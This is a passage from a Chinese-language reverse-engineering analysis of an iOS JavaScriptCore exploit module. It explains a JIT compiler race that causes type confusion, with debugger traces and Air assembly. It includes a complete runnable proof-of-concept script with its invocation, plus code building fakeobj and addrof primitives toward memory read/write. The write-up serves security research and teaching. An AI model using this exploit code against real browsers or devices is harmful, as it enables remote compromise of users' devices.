// 这将 structS3 转换到我们的"S2"
delete structS3.p1;
structS3.p1 = 0x1337;
structS3.p2 = 0x1337;
// 现在它是我们的最终"S3"结构
```

然后他们需要训练运行时将 obj 视为 S1 或 S3，但同时需要避免某些优化。为此他们在上面的代码周围创建了以下构造：

```
function toJIT(useS3) {
    let obj = structS1;
    if (useS3) {
        obj = structS3;
        (0)[0]
    }
    let typeConfused = obj.p1;
    if (useS3) typeConfused = floatArrWProp2;
    f64Arr[0] = typeConfused[1];
    i32Arr[0] = i32Arr[0] + 16;
    typeConfused[1] = f64Arr[0];
}
```

现在我不是 100% 确定为什么需要这个确切的构造，但我可以告诉你 `(0)[0]` 充当”JIT 屏障”。通常 JIT 会在死代码消除阶段将此代码优化掉，但似乎有一个常量整数基址阻止了它进行此优化（我假设因为没有常规 JS 代码会有它），这意味着它必须发出一个可能有副作用的原始属性访问。这强烈促使 JIT 在 useS3 为真时不进行优化，在后续的分层升级中我们也看到它只为 S1 情况发出代码，并为 S3 情况回退到解释器，但在类型观察期间它仍然会看到两种情况，因此为 obj 创建结构集 {S1, S3}。

原始漏洞利用在属性访问上方还有 `"uo" in obj;`，但即使没有它漏洞仍然可以触发。我猜测它放在那里是为了强制 JIT 在那里发出结构运行时检查，但这纯粹是我的推测。

还有一个注意事项：在 CFA 之后，编译器还会有常量折叠阶段，它将再次以与 CFA 完全相同的参数调用 `tryGetConstantProperty`，因此它也会成功并返回一个浮点数组。然后 JIT 将继续把 p1 的值折叠到生成的代码中，而不是发出属性访问。这就是将攻击转化为竞态的原因，因为漏洞利用需要 `tryGetConstantProperty` 在 CFA 调用中成功但在常量折叠期间失败。幸运的是，这很容易通过在主线程上的两次调用之间更改 obj 的结构类型来实现，因为 `tryGetConstantProperty` 会在 obj 的结构不在预期集合中时退出，导致 JIT 发出属性访问而不是折叠值，但仍然基于 CFA 阶段的错误类型信息进行操作。

综合起来，函数调用如下：

```
const jitIterTotal = 0x1000000;
const jitIterTrain = 0x20000;
for (let jitIterCnt = 0; jitIterCnt < jitIterTotal; jitIterCnt++) {
    if (jitIterCnt > jitIterTrain) {
        toJIT(false,true); // 强制编译
    }else{
        toJIT(jitIterCnt % 2 && jitIterCnt < 256, jitIterCnt > 4096); // 训练
    }
    if (jitIterCnt == jitIterTrain) {delete structS1.p2;} // 触发结构转换到 S2
}
// 然后在 S1/S3 之外修改 p1 以避免观察点
delete structS1.p1;
structS1.p1 = fakeFloatArr;
structS1.p2 = 1;
// structS1 现在是 S3（绕过运行时检查）
toJIT(false, false); // 触发
```

其中第二个参数是快速路径，用于完全跳过函数中的执行，推测是为了不打扰类型信息。fakeFloatArr 在循环之前这样创建：

```
let victimObj = {prop1: 1, prop2: 2};
let fakeFloatArr = [1.1, victimObj];
```

当漏洞成功触发时，fakeFloatArr 将被解释为常规浮点数组，fakeFloatArr[1] 将不再指向 victimObj，而是指向 victimObj 的第一个属性，该属性完全由攻击者控制，可以用作伪造对象原语。

单独来看，由于两个编译器阶段之间的竞态窗口极难从 JS 侧命中，触发漏洞相当困难。因此，漏洞利用在重要代码周围填充了虚拟代码来减慢编译过程，这基本上在我的机器上给了约 80% 的命中率。虚拟代码只是一个不容易被优化掉的简单循环：`while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;`

漏洞利用做的另一件我没有解释的事情是在 JIT 代码生成后立即触发 Eden GC：

```
for (let t = 0; t < 0x100000; t++) new Array(13.37, 13.37, 13.37, 13.37);
```

我认为它可能有两个目的：

- 它会延迟 JIT 热循环和触发之间的执行，这增加了函数作为 JIT 代码可用的可能性（尽管机会已经非常高）
- 它会清理 Eden 堆，正如我们将在下一阶段看到的，代码然后会进行堆喷射，所以干净的堆状态会大大帮助

但即便没有它，漏洞仍可触发。

#### 3.2.3.1. 确认理论和漏洞实验

为了确认漏洞，我使用 `--dumpAirGraphAtEachPhase=true` 转储了成功和失败运行的 Air 汇编，然后比较两者。

在这样做时，我看到在失败的情况下我们将 floatArrWProp1 的值常量折叠到函数中：

```
Air BB#8: ; frequency = 1.000000
Air   Predecessors: #6, #7
Air     Move $0x101031390, %x0 ; 折叠常量
Air     Move (%x0), %x0
Air     Move32 -8(%x0), %x1
Air     Patch &Branch32(3,SameAsRep)3, BelowOrEqual, %x1, $1, $0x101031388
Air     MoveDouble 8(%x0), %q0
[...]
```

因此我想到 `tryGetConstantProperty` 可能被多次调用，但在常量折叠阶段失败。

我决定通过在 `tryGetConstantProperty` 上设置断点来确认这一点，确实它被命中了多次。

为了完全确认不同代码生成的原因，我使用了这个断点：

```
(lldb) break set -n tryGetConstantProperty
(lldb) break command add
> bt
> break set -o -a $lr -C "reg read x0" -C "c"
> c
> DONE
(lldb) c
```

产生以下输出（按 “x0 =” 过滤）：

```
x0 = 0x0000000101031388       x0 = 0x0000000101031388
      x0 = 0x0000000101031388       x0 = 0x0000000101031388
      x0 = 0x0000000000000000       x0 = 0x0000000000000000
      x0 = 0x0000000000000000       x0 = 0x0000000000000000
      x0 = 0x0000000101031388       x0 = 0x0000000101031388 <--- [0]
      x0 = 0x0000000000000000       x0 = 0x0000000101031388 <--- [1] 差异
      x0 = 0x0000000000000000       x0 = 0x0000000000000000
      x0 = 0x0000000000000000       x0 = 0x0000000000000000
      x0 = 0x0000000000000000       x0 = 0x0000000000000000
      x0 = 0x0000000000000000       x0 = 0x0000000000000000
      x0 = 0x0000000000000000
      x0 = 0x0000000000000000
      x0 = 0x0000000000000000
      x0 = 0x0000000000000000
      x0 = 0x0000000000000000
      x0 = 0x0000000000000000
      x0 = 0x0000000000000000
      x0 = 0x0000000000000000
      x0 = 0x0000000000000000
      x0 = 0x0000000000000000
```

确实，查看回溯跟踪，[0] 在 CFA 中，[1] 在常量折叠阶段。

成功类型混淆的版本生成以下 Air 汇编：

```
Air BB#8: ; frequency = 1.000000
Air   Predecessors: #6, #7
Air     Move 8(%tmp20), %tmp37                  ; 加载 structS1 butterfly
Air     Move -16(%tmp37), %tmp25                ; 从 butterfly 加载 p1
                                                 ; v-- 错误的 cell 标签时退出
Air     Patch &BranchTest64(3,SameAsRep)1, NonZero, %tmp25, 0xfffe000000000002, %tmp25, %tmp25
Air     Move 8(%tmp25), %tmp24                  ; 获取 p1 butterfly
Air     Move32 -8(%tmp24), %tmp34               ; 从 butterfly 加载 publicLength
Air     Move $1, %tmp35                         ; [1] 索引
                                                 ; v-- 边界检查
Air     Patch &Branch32(3,SameAsRep)3, BelowOrEqual, %tmp34, $1, %tmp25
Air     MoveDouble 8(%tmp24), %ftmp1            ; 从 butterfly[1] 原始 double 加载
Air BB#8: ; frequency = 1.000000
Air   Predecessors: #6, #7
Air     Move 8(%x2), %x0                        ; 加载 obj butterfly
Air     Move -16(%x0), %x1                      ; 从 butterfly 加载 p1
Air     Patch &Patchpoint0, $0x1034f4150        ; ???
Air     Move $0xfffe000000000002, %x0           ; 获取预期的 cell 标签
Air     Patch &BranchTest64(3,SameAsRep)1, NonZero, %x1, %x0, %x1, %x1 ; 错误的 cell 标签时退出
Air     Move 8(%x1), %x0                        ; 获取 typeConfused butterfly
Air     Move32 -8(%x0), %x2                     ; 从 butterfly 加载 publicLength
Air     Patch &Branch32(3,SameAsRep)3, BelowOrEqual, %x2, $1, %x1 ; 边界检查
Air     MoveDouble 8(%x0), %q0                  ; typeConfused[1] 作为 double 加载
Air     Patch &BranchDouble(3,SameAsRep)4, DoubleNotEqualOrUnordered, %q0, %q0, %x1 ; ???
Air     Move $0x780e0000b0, %x2                 ; f64Arr 后端
Air     MoveDouble %q0, (%x2)                   ; 将 typeConfused[1] 存储到 f64Arr[0]
Air     Patch &Patchpoint0, $0x10206e488        ; ???
Air     Patch &Patchpoint0, $0x10206e3c8        ; ???
Air     Move32 (%x2), %x4                       ; 作为 int 加载 i32Arr[0]
Air     Move $65536, %x3                        ; 指针移位的增量
Air     AddLeftShift64 %x3, %x4, $12, %x3
Air     Rshift64 %x3, $12, %x3
Air     Move32 %x3, (%x2)                       ; 将增加的指针存回 i32Arr[0]
Air     Patch &Patchpoint0, $0x10206e3c8        ; ???
Air     MoveDouble (%x2), %q0                   ; 作为 double 加载增加的指针
Air     Patch &Patchpoint0, $0x10206e488        ; ???
Air     Patch &BranchDouble(3,SameAsRep)4, DoubleNotEqualOrUnordered, %q0, %q0, %q0, %x1, %q0 ; ???
Air     MoveDouble %q0, 8(%x0)                  ; 将增加的指针存回 typeConfused[1]
Air     Move $10, %x0
Air     Ret64 %x0
```

另一项对我有帮助的工作是查看所有变量的结构 ID。为此我们可以[下载](https://s3-us-west-2.amazonaws.com/minified-archives.webkit.org/mac-sonoma-x86_64%20arm64-release/272535@main.zip)一个有漏洞的 JSC 版本，然后使用 describe 打印结构 ID：

```
创建后
Object: 0x1064f4150 with butterfly 0x0(base=0xfffffffffffffff8) (Structure 0x30000a780:[0xa780/42880, Object, (0/0, 0/0){}, NonArray, Proto:0x106444180, Leaf]), StructureID: 42880
Object: 0x1064f4160 with butterfly 0x0(base=0xfffffffffffffff8) (Structure 0x30000a780:[0xa780/42880, Object, (0/0, 0/0){}, NonArray, Proto:0x106444180, Leaf]), StructureID: 42880
p1/p2 赋值后
Object: 0x1064f4150 with butterfly 0x70630026c8(base=0x70630026a0) (Structure 0x30000a860:[0xa860/43104, Object, (0/0, 2/4){p1:64, p2:65}, NonArray, Proto:0x106444180, Leaf]), StructureID: 43104
Object: 0x1064f4160 with butterfly 0x70630026e8(base=0x70630026c0) (Structure 0x30000a860:[0xa860/43104, Object, (0/0, 2/4){p1:64, p2:65}, NonArray, Proto:0x106444180, Leaf]), StructureID: 43104
structS3.p2 删除后
Object: 0x1064f4150 with butterfly 0x70630026c8(base=0x70630026a0) (Structure 0x30000a860:[0xa860/43104, Object, (0/0, 2/4){p2:65, p1:64}, NonArray, Proto:0x106444180]), StructureID: 43104
Object: 0x1064f4160 with butterfly 0x70630026e8(base=0x70630026c0) (Structure 0x30000a8d0:[0xa8d0/43216, Object, (0/0, 2/4){p1:64}, NonArray, Proto:0x106444180, Leaf]), StructureID: 43216
structS3.p1 删除后
Object: 0x1064f4150 with butterfly 0x70630026c8(base=0x70630026a0) (Structure 0x30000a860:[0xa860/43104, Object, (0/0, 2/4){p2:65, p1:64}, NonArray, Proto:0x106444180]), StructureID: 43104
Object: 0x1064f4160 with butterfly 0x70630026e8(base=0x70630026c0) (Structure 0x30000a940:[0xa940/43328, Object, (0/0, 2/4){}, NonArray, Proto:0x106444180, Leaf]), StructureID: 43328
structS3.p1 赋值后
Object: 0x1064f4150 with butterfly 0x70630026c8(base=0x70630026a0) (Structure 0x30000a860:[0xa860/43104, Object, (0/0, 2/4){p2:65, p1:64}, NonArray, Proto:0x106444180]), StructureID: 43104
Object: 0x1064f4160 with butterfly 0x70630026e8(base=0x70630026c0) (Structure 0x30000a9b0:[0xa9b0/43440, Object, (0/0, 2/4){p1:64}, NonArray, Proto:0x106444180, Leaf]), StructureID: 43440
structS3.p2 赋值后
Object: 0x1064f4150 with butterfly 0x70630026c8(base=0x70630026a0) (Structure 0x30000a860:[0xa860/43104, Object, (0/0, 2/4){p2:65, p1:64}, NonArray, Proto:0x106444180]), StructureID: 43104
Object: 0x1064f4160 with butterfly 0x70630026e8(base=0x70630026c0) (Structure 0x30000aa20:[0xaa20/43552, Object, (0/0, 2/4){p1:64, p2:65}, NonArray, Proto:0x106444180, Leaf]), StructureID: 43552
structS1.p2 删除后
Object: 0x1064f4150 with butterfly 0x70630026c8(base=0x70630026a0) (Structure 0x30000a8d0:[0xa8d0/43216, Object, (0/0, 2/4){p1:64}, NonArray, Proto:0x106444180]), StructureID: 43216
Object: 0x1064f4160 with butterfly 0x70630026e8(base=0x70630026c0) (Structure 0x30000aa20:[0xaa20/43552, Object, (0/0, 2/4){p1:64, p2:65}, NonArray, Proto:0x106444180, Leaf (Watched)]), StructureID: 43552
structS1.p1 删除后
Object: 0x1064f4150 with butterfly 0x70630026c8(base=0x70630026a0) (Structure 0x30000a940:[0xa940/43328, Object, (0/0, 2/4){}, NonArray, Proto:0x106444180]), StructureID: 43328
Object: 0x1064f4160 with butterfly 0x70630026e8(base=0x70630026c0) (Structure 0x30000aa20:[0xaa20/43552, Object, (0/0, 2/4){p2:65, p1:64}, NonArray, Proto:0x106444180, Leaf (Watched)]), StructureID: 43552
structS1.p1 赋值后
Object: 0x1064f4150 with butterfly 0x70630026c8(base=0x70630026a0) (Structure 0x30000a9b0:[0xa9b0/43440, Object, (0/0, 2/4){p1:64}, NonArray, Proto:0x106444180]), StructureID: 43440
```

如果你想的话可以自己尝试 PoC（点击展开）

```
let victimObj = {prop1: 1, prop2: 2}; // 漏洞利用最终将在此对象上获得一个损坏的指针，使其不再指向对象头部而是指向 prop1&prop2，从而允许我们伪造一个对象
let fakeFloatArr = [1.1, victimObj];

let floatArrWProp1 = [1.1, 1.1];
floatArrWProp1.prop = 1.1;
let floatArrWProp2 = [1.1, 2.2];
floatArrWProp2.prop = 1.1;

function newTarget() {}
let structS1 = Reflect.construct(Object, [], newTarget);
let structS3 = Reflect.construct(Object, [], newTarget);
//print("创建后"); print(describe(structS1)); print(describe(structS3));
// 42880/42880
structS1.p1 = floatArrWProp1;
structS1.p2 = floatArrWProp1;
structS3.p1 = 0x1337;
structS3.p2 = 0x1337;
//print("p1/p2 赋值后"); print(describe(structS1)); print(describe(structS3));
// 43104/43104
delete structS3.p2;
// print("structS3.p2 删除后"); print(describe(structS1)); print(describe(structS3));
// 43104/43216
delete structS3.p1;
// print("structS3.p1 删除后"); print(describe(structS1)); print(describe(structS3));
// 43104/43328
structS3.p1 = 0x1337;
// print("structS3.p1 赋值后"); print(describe(structS1)); print(describe(structS3));
// 43104/43440
structS3.p2 = 0x1337;
// print("structS3.p2 赋值后"); print(describe(structS1)); print(describe(structS3));
// 43104/43552

let compilerSlowDownObj = {}; // {guard_p1: 1}; // {guard_p1: 1,p1: [1.1, 2.2]};

// 用于混淆的数组
let i32Arr = new Uint32Array(2);
let f64Arr = new Float64Array(i32Arr.buffer);

function toJIT(useS3, skipEverything) {
    // 这是为了让 JIT 永远不会看到 obj 变成结构类型 2（这在删除后可能发生）
    if (skipEverything) {return;}

    let obj = structS1;
    if (useS3) {
        obj = structS3;
        // JIT 屏障 - 这可能有副作用，所以 JIT 必须忘记 obj 的类型
        (0)[0]
    }

    // 减慢编译器
    let slowdownLoopCnt = 0;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;

    // 原始漏洞利用这样做 - 我假设是为了在这里强制类型检查而不是稍后做 - 但我可以移除它仍然崩溃
    /*"uo" in obj;*/
    let typeConfused = obj.p1; // JIT 编译器假设 typeConfused 是一个包含两个浮点数的数组
    if (useS3) typeConfused = floatArrWProp2;
    f64Arr[0] = typeConfused[1]; // 由于上面的假设，这是一个简单的存储
    i32Arr[0] = i32Arr[0] + 16;
    typeConfused[1] = f64Arr[0]; // 这也是一个简单的存储

    // 再次减慢编译器
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;
    while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--; while (slowdownLoopCnt < 1) {compilerSlowDownObj.guard_p1=1;slowdownLoopCnt++;}slowdownLoopCnt--;

}

// 现在他们需要 JIT 这个函数
const jitIterTotal = 0x1000000;
const jitIterTrain = 0x20000;
for (let jitIterCnt = 0; jitIterCnt < jitIterTotal; jitIterCnt++) {
    if (jitIterCnt > jitIterTrain) {
        // 强制编译
        toJIT(false,true);
    }else{
        // 训练
        toJIT(jitIterCnt % 2 && jitIterCnt < 256, jitIterCnt > 4096);
    }
    if (jitIterCnt == jitIterTrain) {
        delete structS1.p2;
        // print("structS1.p2 删除后"); print(describe(structS1)); print(describe(structS3));
        // 43216 / 43552
    }
}

// 现在函数有望被错误编译
for (let t = 0; t < 0x100000; t++) new Array(13.37, 13.37, 13.37, 13.37); // 强制 GC（假设因为调用 gc() 也可以）
delete structS1.p1; // 完全剥离签名？
//print("structS1.p1 删除后"); print(describe(structS1)); print(describe(structS3));
// 43328 / 43552
structS1.p1 = fakeFloatArr;
// print("structS1.p1 赋值后"); print(describe(structS1)); print(describe(structS3));
// 43440 / 43552
structS1.p2 = 1;
// print("structS1.p2 赋值后"); print(describe(structS1)); print(describe(structS3));
// 43552 / 43552
// 此时 structS1 又是 structS3 了，所以我们可以调用函数而不会进入慢路径
toJIT(false,false); // 如果一切顺利，这将损坏 fakeFloatArr[1] 使其指向 victimObj+0x10 而不是 victimObj

// 现在强制崩溃
let converter32 = new Uint32Array(2);
let converterFloat = new Float64Array(converter32.buffer);
let i32objtofloat = function (t) {converter32[0] = t[0]; converter32[1] = t[1] - 0x20000; return converterFloat[0]}
victimObj.prop1 = i32objtofloat([201527, 16783110]); // 有效的 JS 对象头部？
JSON.stringify(structS1) // 只是触发崩溃
```

并通过以下方式调用：

```
DYLD_FRAMEWORK_PATH=./272535@main/Release/ ./272535@main/Release/jsc poc.js
```

#### 3.2.4. 在 cassowary 模块中的集成

cassowary 模块包含两个函数：一个导出函数用于执行单次漏洞利用尝试，另一个是包含实际漏洞利用及所有相关代码的主函数。这个较大的函数包含：

- 相关偏移量
- 一个根据 iOS 版本更改偏移量的函数
- 辅助函数
- 一个包含实际漏洞利用的大函数
- 一个在后台工作线程中运行漏洞利用的函数
- 一个读写类
- 一个处理 64 位数字的类
- 主代码：检测是否在工作线程中运行，如果不是则创建一个，然后在其内部运行漏洞利用

使用工作线程的目的可能是为漏洞利用提供一个干净的执行环境，以提高确定性，并允许通过重启工作线程轻松重试。在工作线程中获得读写原语后，它通过损坏主线程的栈将其传输到主线程（稍后详述），这非常巧妙，而且不会给设计增加太多复杂性，所以我认为他们使用工作线程的决定是合理的。

内部漏洞利用函数包含辅助函数和五个主要函数：

- 触发漏洞并获取未对齐指针（在上一节中描述）
- 利用它获得早期读写能力
- 将早期读写升级为稳定读写
- 测试读写原语
- 清理
- 将读写原语导出到主线程

#### 3.2.5. 从未对齐指针获得早期读写能力

他们从类型混淆中获得的未对齐指针现在指向 victimObj 的 prop1 和 prop2，访问它意味着引擎将 prop1 解释为伪造的 JSCell 头部，将 prop2 解释为对象的 butterfly 指针。这基本上是一个经典的 fakeobj 原语。

由此，漏洞利用将通过创建一个伪造的浮点数组对象（通过 prop1 中的伪造 JSCell 头部）来创建 addrof 原语，该对象有一个 butterfly 指针指向另一个 JS 对象（通过将 prop2 设置为 targetObj）。然后对伪造浮点数组的任何元素访问都将跟随 butterfly 指针到 targetObj 并允许在其上进行读写。对于 addrof，攻击者只需将一个对象放入 targetObj 的内联属性之一，然后从伪造浮点数组中的该索引读取以获取对象的地址。

然而实际情况并非如此简单，因为引擎可能会执行检查并拒绝伪造的浮点数组。因此，漏洞利用实际上围绕其 JIT 编译的函数构建 addrof 原语，以规避这些检查。这也带来了次要收益：提供相对越界写入原语：

```
function jittedWriter(t, n) {
    let r = exploit_module.gRWArray1[0];
    f64_arrbuf7[0] = r[2];
    f64_arrbuf7[1] = r[4];
    f64_arrbuf7[2] = r[5];
    f64_arrbuf7[3] = r[0];
    f64_arrbuf7[4] = r[1];
    r = exploit_module.gRWArray1[2];
    r[t] = n
}
```

他们从 `exploit_module.gRWArray1[0]` 复制 5 个浮点数到另一个全局数组，然后向 `exploit_module.gRWArray1[2]` 的任意索引写入一个浮点数。

我假设使用这些索引的原因是为了防止 JIT 同时加载 `gRWArray1[0]` 和 `gRWArray1[2]`，或将 5 次加载优化为向量加载。

他们在索引 0 和 2 都是训练对象时 JIT 这个函数：

```
let training_obj_mbe = {p1: 1, p2: 1, length: 16};
Array.prototype.fill.call(training_obj_mbe, 1.1);
[...]
exploit_module.gRWArray1[0] = training_obj_mbe;
exploit_module.gRWArray1[2] = training_obj_mbe;
for (let t = 0; t < 0x100000; t++) jittedWriter(1, 1.1);
```

然后他们创建这个 addrof 函数：

```
m.addrof = function(n) { // po
    targetObj.b1 = n; // 在 butterfly 中设置对象
    exploit_module.gRWArray1[2] = training_obj_mbe; // 避免 obj 2 的副作用（该函数是双用途的）
    jittedWriter(1, 1.1); // 触发
    return f64_to_num(f64_arrbuf7[0]) // 现在他们可以从数组中读取浮点数然后将其转换回数字
};
```

这个函数操作一个特别损坏的 `exploit_module.gRWArray1[0]`，其设置如下：

```
exploit_module.gRWArray1[0] = exploit_module.type_confused_float_arr[1];
exploit_module.type_confused_float_arr[1] = null;
```

其中 `type_confused_float_arr[1]` 是上一阶段中偏移 +0x10 的指针，指向对象的属性，允许他们伪造任意的 JS Cell 头部。

我们有一个未对齐指针指向的对象的设置如下：

```
var fakeHdr = exploit_module.hdr2float([0x31337, 0x1001706]); // m_indexingTypeAndMisc: 6 (NonArrayWithDouble) m_type: 23 (ObjectType) m_flags: 0, m_cellState: 1 (DefinitelyWhite)
exploit_module.flaky_obj.lo = fakeHdr;
exploit_module.flaky_obj.co = targetObj;
```

所以总结一下：此时 `exploit_module.gRWArray1[0]` 指向 `flaky_obj+0x10`（得益于上一阶段/漏洞），那里有一个伪造的 JS Cell 头部，结构 ID 为 0x31337，类型标志为 0x1001706，编码为双精度数组，后面跟着一个指向 targetObj 的伪造 butterfly。然后他们有一个操作浮点数组的 JIT 函数，其类型检查会看到伪造头部的类型并通过，然后作为浮点数组访问 butterfly，允许他们将 targetObj 的 b1 属性作为浮点数读取。因此，通过在该属性中存储一个对象，然后调用 JIT 函数，他们可以获得任何 JS 对象的 addrof 原语。

旁注：`hdr2float` 特别从头部值的第二部分减去 0x20000，这是因为运行时会将第 49 位设置为”装箱”此值——基本上将其标记为浮点数，代码必须考虑到这一点。

